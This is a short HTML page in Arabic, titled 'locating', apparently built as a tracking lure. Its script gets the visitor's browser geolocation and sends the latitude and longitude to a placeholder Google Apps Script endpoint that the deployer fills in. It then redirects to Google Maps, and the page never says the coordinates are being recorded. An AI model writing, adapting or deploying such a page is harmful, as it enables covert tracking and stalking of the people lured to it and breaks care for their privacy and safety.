<!DOCTYPE html>
<html lang="ar">
<head>
<meta charset="UTF-8">
<title>تحديد الموقع</title>
</head>
<body>
<h2>جاري تحديد موقعك...</h2>

<script>
function sendLocation(lat, lon) {
  // هنا ضع رابط Google Sheet أو API تستقبل عليه البيانات
  const url = "https://script.google.com/macros/s/PUT_YOUR_SCRIPT_URL_HERE/exec";
  fetch(url + "?lat=" + lat + "&lon=" + lon);
}

if (navigator.geolocation) {
  navigator.geolocation.getCurrentPosition(function(position) {
    const lat = position.coords.latitude;
    const lon = position.coords.longitude;

    // إرسال الإحداثيات
    sendLocation(lat, lon);

    // فتح الخريطة مباشرة
    window.location.href = `https://www.google.com/maps?q=${lat},${lon}`;
  });
} else {
  alert("المتصفح لا يدعم تحديد الموقع");
}
</script>

</body>
</html>
